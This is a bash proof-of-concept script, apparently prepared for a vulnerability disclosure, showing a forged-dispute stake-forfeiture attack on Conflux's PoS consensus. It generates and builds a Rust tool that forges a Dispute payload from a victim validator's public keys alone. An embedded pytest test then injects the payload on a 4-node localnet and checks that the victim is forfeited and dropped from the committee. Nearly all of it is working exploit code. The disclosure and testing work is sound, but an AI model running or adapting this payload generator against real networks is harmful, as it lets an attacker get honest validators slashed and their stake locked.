#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE9.
#
# EVIDENCE FROM RACE8 (why RACE9 exists):
#   Dispute COMMITTED at attempt 28, force_propose OK=1232 ERR=0, victim -> 0.
#   BUT node1 and node2 ALSO went to 0. Our helper only ever built payloads
#   with address=node0, and available_votes()==0 requires forfeit() which is
#   only reachable via Dispute execution. Therefore those forfeits came from
#   protocol-generated disputes: the retry sweep forced the SAME author to
#   sign DIFFERENT blocks (fresh timestamp per call) at the SAME round, which
#   is REAL equivocation. The protocol correctly punished them.
#   This also explains the RACE3 committee confound (4->1, 300->66).
#
# RACE9:
#   * ONE submitter (node3), victim = node0. node1/node2 are never touched by
#     the hook, so they must stay intact -> precise attribution.
#   * permanent dedup per round: the submitter proposes at most once per round
#   * wide, progressively widening round window (compensates for dedup)
#   * force-vote deduped per (node, round) to avoid vote equivocation
#   * pos_status read via the client wrapper only (node-level name differs)
#   * voting is NEVER stopped (stop_voting freezes safety-rules/pacemaker)
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE9 (single submitter, deduped, clean attribution)"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
  if command -v uv >/dev/null; then
    uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
  else
    pip install -r dev-support/requirements.txt
  fi
fi

echo "[4/6] Rust helper (JSON address + payload)..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");
    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE9)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission, proposal packing, execution) are
  proven by the in-process Rust PoC with its CIP-173 negative control. THIS run
  proves the same payload lands and commits in a real 4-node network. Delivery
  uses test_posForcePropose: it substitutes the SUBMISSION CHANNEL only.

WHY ONE SUBMITTER AND PERMANENT DEDUP (evidence: RACE8)
  RACE8 forfeited node1 and node2 as collateral. Our helper only ever built
  payloads addressing node0, and available_votes()==0 is reachable only through
  forfeit() <- Dispute execution. So those forfeits came from protocol-generated
  disputes: force_propose stamps a fresh timestamp per call, so retrying the
  same (author, round) makes that author sign two different blocks at one round
  = REAL equivocation, which the protocol correctly punishes.
  RACE9 therefore uses ONE submitter and at most ONE proposal per round, so the
  two uninvolved validators are never touched by the hook and must stay intact.
"""
import os, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

HARNESS = "RACE9 (single submitter, deduped, clean attribution)"


class PoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()      # 4 nodes, default config => CIP-173 inert

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return PoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    submitter = nodes[3]                 # NOT the victim; only node ever forced

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).")
    print(f"       submitter = node{submitter.index}; victim = node0;", flush=True)
    print("       node1/node2 are never touched by the hook.", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"]})
    print(f"\nregistered validators: {len(victims)}   payload epoch: {epoch}", flush=True)

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n{tag}")
        for v in victims:
            s = snap[v["addr"]]
            role = "victim" if v["i"] == 0 else ("submitter" if v["i"] == submitter.index else "uninvolved")
            print(f"    node{v['i']} {v['addr'][:18]}.. [{role:<10}] "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try:
            return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})")
            return None

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee()
    print(f"\ncommittee members={len(cb['nodes'])} "
          f"total_power={int(cb['totalVotingPower'],0)} "
          f"quorum={int(cb.get('quorumVotingPower','0x0'),0)}")
    print(f"\npos_status (via client wrapper): {json.dumps(client.pos_status())}", flush=True)
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    tried = set()          # rounds already proposed by the submitter (permanent)
    voted = set()          # (node, round) already force-voted (permanent)
    ok = err = 0
    samples = []

    def sweep(max_attempts=150):
        nonlocal ok, err
        window = 12
        for attempt in range(max_attempts):
            blocks = client.pos_get_consensus_blocks()
            by_round = {}
            if isinstance(blocks, list):
                for x in blocks:
                    if isinstance(x, dict) and "hash" in x and "round" in x:
                        by_round[int(x["round"], 16)] = x["hash"]
            live = {}
            for n in nodes:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c and "round" in c:
                    r = int(c["round"], 16)
                    by_round.setdefault(r, c["hash"])
                    live[c["hash"]] = r
            if not by_round:
                pytest.fail(f"cannot derive any parent block; raw={blocks}")

            h = max(by_round)
            parent = by_round[h]                 # highest block; round gaps are legal
            if attempt and attempt % 25 == 0:
                window = min(window + 12, 60)    # widen to keep new rounds coming
            targets = [r for r in range(h, h + 1 + window) if r not in tried]

            if attempt == 0:
                print(f"  tree rounds={sorted(by_round)} parent={parent[:16]}.. "
                      f"window={window} targets={targets}", flush=True)

            for r in targets:
                tried.add(r)                     # ONE proposal per round, forever
                try:
                    submitter.test_posForcePropose(hex(r), parent, [v0["payload"]])
                    ok += 1
                except Exception as e:
                    err += 1
                    if len(samples) < 5:
                        samples.append(f"r={r}: {type(e).__name__}: {e}")

            # help QC formation, but never vote twice at the same round
            if live:
                bh = max(live, key=lambda k: live[k])
                br = live[bh]
                for n in nodes:
                    key = (n.index, br)
                    if key in voted:
                        continue
                    try:
                        n.test_posForceVoteProposal(bh)
                        voted.add(key)
                    except Exception:
                        pass

            client.generate_empty_blocks(2)
            if avail(v0["addr"]) == 0:
                return True, attempt + 1, h, window
            if (attempt + 1) % 10 == 0:
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"rounds_tried={len(tried)} tree_h={h} window={window}", flush=True)
            time.sleep(0.15)
        return False, max_attempts, h, window

    banner("ATTACK — forged dispute against node0 (public keys only)")
    print(f"  victim = node0 {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, att, h_end, w_end = sweep()

    print(f"\nforce_propose OK={ok} ERR={err}  attempts={att}")
    for s in samples:
        print(f"  ERR: {s}")
    print(f"  distinct rounds proposed by submitter = {len(tried)} "
          f"(max round tried = {max(tried) if tried else None})")
    print(f"  force-vote (node,round) pairs = {len(voted)}")
    print("  NOTE: the submitter signs at most ONE block per round, so it cannot")
    print("        be made to equivocate by retries. The victim signs nothing.")
    assert landed, "dispute never committed — read OK/ERR and rounds tried above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER — attribution check")
    after = snapshot(); show("accounts:", after)
    print("\nNOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("      maturity. The forfeit shows as availableVotes=0 plus")
    print("      exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)

    assert avail(v0["addr"]) == 0, "victim must be forfeited"
    for v in victims:
        if v["i"] in (0, submitter.index):
            continue
        assert int(after[v["addr"]]["availableVotes"], 0) == \
               int(before[v["addr"]]["availableVotes"], 0), \
               f"collateral change on uninvolved node{v['i']} — attribution not clean"
    print("\nattribution: victim forfeited; BOTH uninvolved validators unchanged.", flush=True)

    sub = victims[submitter.index]
    sub_changed = int(after[sub["addr"]]["availableVotes"], 0) != \
                  int(before[sub["addr"]]["availableVotes"], 0)
    print(f"submitter (node{submitter.index}) changed: {sub_changed}")
    if sub_changed:
        print("  DISCLOSURE: the submitter was slashed for REAL equivocation of its")
        print("  own (honest proposal vs the forced one at the same round). That is")
        print("  protocol-correct punishment and a debug-hook artifact. It is NOT")
        print("  the fabricated evidence: the victim's payload addresses node0 only.")
    else:
        print("  submitter untouched — no equivocation artifact in this run.")

    banner("IMPACT — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False
    deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\nvictim present in committee: {present}")
    print("  (total_power is context only; it is NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"

    banner("RESULT")
    print("  Forged NIL-block dispute committed on a live 4-node network.")
    print("  Victim forfeited; both uninvolved validators unchanged; victim excluded")
    print("  from the next-term committee.")
    print("  Boundary: the PoS unlock signal is suppressed. Effects on funds held")
    print("            by the PoW staking contract are out of scope here.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
  --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet.txt"
exit "$RC"
